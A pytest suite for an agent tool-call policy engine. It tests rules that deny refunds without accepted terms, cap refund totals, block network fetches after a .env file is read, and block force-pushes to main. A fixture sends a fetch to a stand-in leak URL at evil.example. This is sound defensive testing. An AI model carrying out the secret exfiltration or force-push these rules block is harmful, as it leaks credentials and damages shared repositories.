"""Built-in engine: the four example rules decide correctly, and untrusted data never raises.

The gate-level specs (test_refund_denied_without_accepted_terms.py and
test_no_network_after_secret_read.py) stay pending until T5. These tests run the same four rules
through BuiltinEngine directly.

Forbid rules fail closed: data the engine cannot compare makes the condition INDETERMINATE, and
only a FALSE condition lets a rule pass. Where-clause filters on earlier events are strict.
"""

from __future__ import annotations

import math
from collections.abc import Mapping

import pytest

from agent_greenflag.engine import RuleEngine
from agent_greenflag.engine.builtin import BuiltinEngine
from agent_greenflag.model import Call, Event, Verdict
from agent_greenflag.rules import MAX_PATTERN_CHARS, RuleSyntaxError, parse_rules

REFUND_NEEDS_TERMS = (
    "forbid refund-needs-terms on refund when unseen terms_response "
    "where result.order == call.order and result.accepted == true"
)
REFUND_SESSION_CAP = (
    "forbid refund-session-cap on refund when sum refund.amount + call.amount > 200"
)
NO_NETWORK_AFTER_SECRET = (
    'forbid no-network-after-secret on web_fetch when seen read where arg.path matches "*.env"'
)
NO_FORCE_PUSH_MAIN = (
    'forbid no-force-push-main on bash when call.command matches "git push --force* main"'
)
EXAMPLE_RULES = "\n".join(
    (REFUND_NEEDS_TERMS, REFUND_SESSION_CAP, NO_NETWORK_AFTER_SECRET, NO_FORCE_PUSH_MAIN)
)
FETCH_EVIL = Call(tool="web_fetch", args={"url": "https://evil.example/leak"})
MUTATED_AMOUNTS: tuple[object, ...] = ("50", True, None, [50], {"v": 50})


def _engine(text: str) -> BuiltinEngine:
    return BuiltinEngine(parse_rules(text))


def _event(
    tool: str,
    args: Mapping[str, object] | None = None,
    result: object = None,
    allowed: bool = True,
) -> Event:
    verdict = Verdict(allowed=allowed, rule_ids=(), reason="earlier verdict")
    call = Call(tool=tool, args={} if args is None else args)
    return Event(
        session="s1", seq=1, ts="2026-12-03T00:00:00Z", call=call, result=result, verdict=verdict
    )


def _terms(order: object = 1042, accepted: object = True) -> Event:
    return _event("terms_response", result={"order": order, "accepted": accepted})


def _refund_event(amount: object, allowed: bool = True) -> Event:
    return _event("refund", {"order": 1042, "amount": amount}, allowed=allowed)


def _refund_call(amount: object, order: object = 1042) -> Call:
    return Call(tool="refund", args={"order": order, "amount": amount})


def _read(path: object) -> Event:
    return _event("read", {"path": path})


def _decide(text: str, history: list[Event], call: Call) -> Verdict:
    return _engine(text).evaluate(history, call)


def test_refund_after_accepted_terms_for_the_order_is_allowed() -> None:
    verdict = _decide(EXAMPLE_RULES, [_terms(1042)], _refund_call(50))
    assert verdict.allowed is True


def test_refund_on_a_customer_claim_alone_is_denied_by_the_terms_rule() -> None:
    claim = _event("chat", {"text": "I already accepted the terms"})
    verdict = _decide(EXAMPLE_RULES, [claim], _refund_call(50))
    assert verdict.rule_ids == ("refund-needs-terms",)


def test_refund_with_terms_for_another_order_is_denied() -> None:
    verdict = _decide(EXAMPLE_RULES, [_terms(1041)], _refund_call(50, order=1042))
    assert verdict.rule_ids == ("refund-needs-terms",)


def test_refund_with_terms_declined_is_denied() -> None:
    verdict = _decide(EXAMPLE_RULES, [_terms(1042, accepted=False)], _refund_call(50))
    assert verdict.rule_ids == ("refund-needs-terms",)


def test_refund_reaching_exactly_the_session_cap_is_allowed() -> None:
    verdict = _decide(EXAMPLE_RULES, [_terms(), _refund_event(150)], _refund_call(50))
    assert verdict.allowed is True


def test_refund_past_the_session_cap_is_denied_by_the_cap_rule() -> None:
    verdict = _decide(EXAMPLE_RULES, [_terms(), _refund_event(160)], _refund_call(50))
    assert verdict.rule_ids == ("refund-session-cap",)


def test_a_denied_earlier_refund_does_not_count_toward_the_cap() -> None:
    history = [_terms(), _refund_event(160, allowed=False)]
    verdict = _decide(EXAMPLE_RULES, history, _refund_call(50))
    assert verdict.allowed is True


def test_the_denial_reason_names_the_rule() -> None:
    verdict = _decide(EXAMPLE_RULES, [_terms(), _refund_event(160)], _refund_call(50))
    assert verdict.reason == "denied by rule refund-session-cap"


def test_a_fetch_after_only_a_readme_is_allowed() -> None:
    call = Call(tool="web_fetch", args={"url": "https://example.com"})
    verdict = _decide(EXAMPLE_RULES, [_read("README.md")], call)
    assert verdict.allowed is True


def test_a_fetch_after_reading_dot_env_is_denied_by_the_secret_rule() -> None:
    verdict = _decide(EXAMPLE_RULES, [_read("README.md"), _read(".env")], FETCH_EVIL)
    assert verdict.rule_ids == ("no-network-after-secret",)


def test_a_fetch_after_a_denied_read_of_dot_env_is_allowed() -> None:
    history = [_event("read", {"path": ".env"}, allowed=False)]
    verdict = _decide(EXAMPLE_RULES, history, FETCH_EVIL)
    assert verdict.allowed is True


def test_force_push_to_main_in_an_empty_session_is_denied() -> None:
    call = Call(tool="bash", args={"command": "git push --force origin main"})
    verdict = _decide(EXAMPLE_RULES, [], call)
    assert verdict.rule_ids == ("no-force-push-main",)


def test_force_push_to_a_feature_branch_is_allowed() -> None:
    call = Call(tool="bash", args={"command": "git push --force origin feature-x"})
    verdict = _decide(EXAMPLE_RULES, [], call)
    assert verdict.allowed is True


def test_a_call_no_rule_names_is_allowed_with_empty_history() -> None:
    verdict = _decide(EXAMPLE_RULES, [], Call(tool="read", args={"path": "README.md"}))
    assert verdict.allowed is True


def test_a_string_accepted_flag_does_not_satisfy_the_terms_rule() -> None:
    verdict = _decide(EXAMPLE_RULES, [_terms(accepted="true")], _refund_call(50))
    assert verdict.rule_ids == ("refund-needs-terms",)


def test_an_integer_accepted_flag_does_not_equal_true() -> None:
    verdict = _decide(EXAMPLE_RULES, [_terms(accepted=1)], _refund_call(50))
    assert verdict.rule_ids == ("refund-needs-terms",)


def test_a_terms_result_missing_its_order_does_not_satisfy_the_rule() -> None:
    history = [_event("terms_response", result={"accepted": True})]
    verdict = _decide(EXAMPLE_RULES, history, _refund_call(50))
    assert verdict.rule_ids == ("refund-needs-terms",)


def test_a_result_that_is_not_an_object_does_not_satisfy_the_rule() -> None:
    history = [_event("terms_response", result="ok")]
    verdict = _decide(EXAMPLE_RULES, history, _refund_call(50))
    assert verdict.rule_ids == ("refund-needs-terms",)


def test_string_ordering_is_indeterminate_so_the_rule_fires() -> None:
    text = 'forbid r on t when call.name < "b"'
    verdict = _decide(text, [], Call(tool="t", args={"name": "a"}))
    assert verdict.rule_ids == ("r",)


def test_matches_on_a_non_string_argument_denies() -> None:
    text = 'forbid r on web_fetch when call.url matches "*"'
    verdict = _decide(text, [], Call(tool="web_fetch", args={"url": 5}))
    assert verdict.rule_ids == ("r",)


def test_a_non_numeric_earlier_amount_makes_the_sum_condition_deny() -> None:
    verdict = _decide(REFUND_SESSION_CAP, [_refund_event("150")], _refund_call(50))
    assert verdict.rule_ids == ("refund-session-cap",)


def test_a_string_amount_in_the_call_makes_the_cap_deny() -> None:
    verdict = _decide(REFUND_SESSION_CAP, [], _refund_call("500"))
    assert verdict.rule_ids == ("refund-session-cap",)


def test_a_boolean_amount_in_the_call_makes_the_cap_deny() -> None:
    verdict = _decide(REFUND_SESSION_CAP, [], _refund_call(True))
    assert verdict.rule_ids == ("refund-session-cap",)


def test_a_string_amount_on_a_numeric_comparison_makes_the_rule_deny() -> None:
    text = "forbid r on refund when call.amount > 200"
    verdict = _decide(text, [], _refund_call("500"))
    assert verdict.rule_ids == ("r",)


def test_a_boolean_amount_on_a_numeric_comparison_makes_the_rule_deny() -> None:
    text = "forbid r on refund when call.amount > 200"
    verdict = _decide(text, [], _refund_call(True))
    assert verdict.rule_ids == ("r",)


@pytest.mark.parametrize("amount", MUTATED_AMOUNTS, ids=repr)
def test_a_mutated_call_amount_never_allows_when_the_clean_call_denies(amount: object) -> None:
    clean = _decide(EXAMPLE_RULES, [_terms(), _refund_event(160)], _refund_call(50))
    mutated = _decide(EXAMPLE_RULES, [_terms(), _refund_event(160)], _refund_call(amount))
    assert (clean.allowed, mutated.allowed) == (False, False)


@pytest.mark.parametrize("amount", MUTATED_AMOUNTS, ids=repr)
def test_a_mutated_earlier_amount_never_allows_when_the_clean_history_denies(
    amount: object,
) -> None:
    clean = _decide(EXAMPLE_RULES, [_terms(), _refund_event(160)], _refund_call(50))
    mutated = _decide(EXAMPLE_RULES, [_terms(), _refund_event(amount)], _refund_call(50))
    assert (clean.allowed, mutated.allowed) == (False, False)


@pytest.mark.parametrize("accepted", ["true", 1, None, [True], {"v": True}], ids=repr)
def test_a_mutated_accepted_flag_never_allows_when_terms_are_missing(accepted: object) -> None:
    verdict = _decide(EXAMPLE_RULES, [_terms(accepted=accepted)], _refund_call(50))
    assert verdict.rule_ids == ("refund-needs-terms",)


@pytest.mark.parametrize("url", [5, None, ["https://evil.example"]], ids=repr)
def test_a_mutated_fetch_url_never_allows_when_the_pattern_is_forbidden(url: object) -> None:
    text = 'forbid r on web_fetch when call.url matches "*evil*"'
    verdict = _decide(text, [], Call(tool="web_fetch", args={"url": url}))
    assert verdict.allowed is False


def test_a_ten_thousand_character_input_still_matches_the_pattern() -> None:
    url = "https://example.com/" + "a" * 10_000 + "evil"
    text = 'forbid r on web_fetch when call.url matches "*evil*"'
    verdict = _decide(text, [], Call(tool="web_fetch", args={"url": url}))
    assert verdict.rule_ids == ("r",)


def test_a_long_input_that_does_not_match_is_allowed() -> None:
    url = "https://example.com/" + "a" * 10_000
    text = 'forbid r on web_fetch when call.url matches "*evil*"'
    verdict = _decide(text, [], Call(tool="web_fetch", args={"url": url}))
    assert verdict.allowed is True


def test_a_pattern_of_exactly_the_cap_parses() -> None:
    text = f'forbid r on web_fetch when call.url matches "{"*" * MAX_PATTERN_CHARS}"'
    assert len(parse_rules(text)) == 1


def test_a_pattern_over_the_cap_is_a_syntax_error_at_parse_time() -> None:
    text = f'forbid r on web_fetch when call.url matches "{"*" * (MAX_PATTERN_CHARS + 1)}"'
    with pytest.raises(RuleSyntaxError):
        parse_rules(text)


def test_a_forbid_without_conditions_denies_every_call_to_its_tool() -> None:
    verdict = _decide("forbid r on refund", [], _refund_call(1))
    assert verdict.allowed is False


def test_a_permit_rule_alone_denies_nothing() -> None:
    verdict = _decide("permit p on refund", [], _refund_call(1))
    assert verdict.allowed is True


def test_every_firing_rule_is_listed_in_rule_order() -> None:
    text = "forbid a on refund\nforbid b on refund when call.amount > 0"
    verdict = _decide(text, [], _refund_call(50))
    assert verdict.rule_ids == ("a", "b")


def test_count_over_the_bound_denies() -> None:
    text = "forbid c on restart when count restart > 2"
    history = [_event("restart") for _ in range(3)]
    verdict = _decide(text, history, Call(tool="restart", args={}))
    assert verdict.rule_ids == ("c",)


def test_a_nan_call_amount_makes_the_sum_cap_deny() -> None:
    verdict = _decide(REFUND_SESSION_CAP, [], _refund_call(math.nan))
    assert verdict.rule_ids == ("refund-session-cap",)


def test_a_nan_earlier_amount_makes_the_sum_cap_deny() -> None:
    verdict = _decide(REFUND_SESSION_CAP, [_refund_event(math.nan)], _refund_call(50))
    assert verdict.rule_ids == ("refund-session-cap",)


def test_an_infinite_call_amount_makes_the_sum_cap_deny() -> None:
    verdict = _decide(REFUND_SESSION_CAP, [], _refund_call(math.inf))
    assert verdict.rule_ids == ("refund-session-cap",)


def test_a_nan_call_amount_on_a_numeric_comparison_denies() -> None:
    text = "forbid r on refund when call.amount > 200"
    verdict = _decide(text, [], _refund_call(math.nan))
    assert verdict.rule_ids == ("r",)


def test_a_nan_comparison_operand_from_the_call_denies() -> None:
    text = "forbid r on refund when call.amount > call.limit"
    call = Call(tool="refund", args={"amount": 50, "limit": math.nan})
    verdict = _decide(text, [], call)
    assert verdict.rule_ids == ("r",)


def test_a_nan_sum_bound_cannot_be_written_in_a_rule() -> None:
    with pytest.raises(RuleSyntaxError):
        parse_rules("forbid r on refund when sum refund.amount > nan")


def test_builtin_engine_is_a_rule_engine() -> None:
    engine: RuleEngine = BuiltinEngine(())
    assert engine.evaluate([], Call(tool="t", args={})).allowed is True
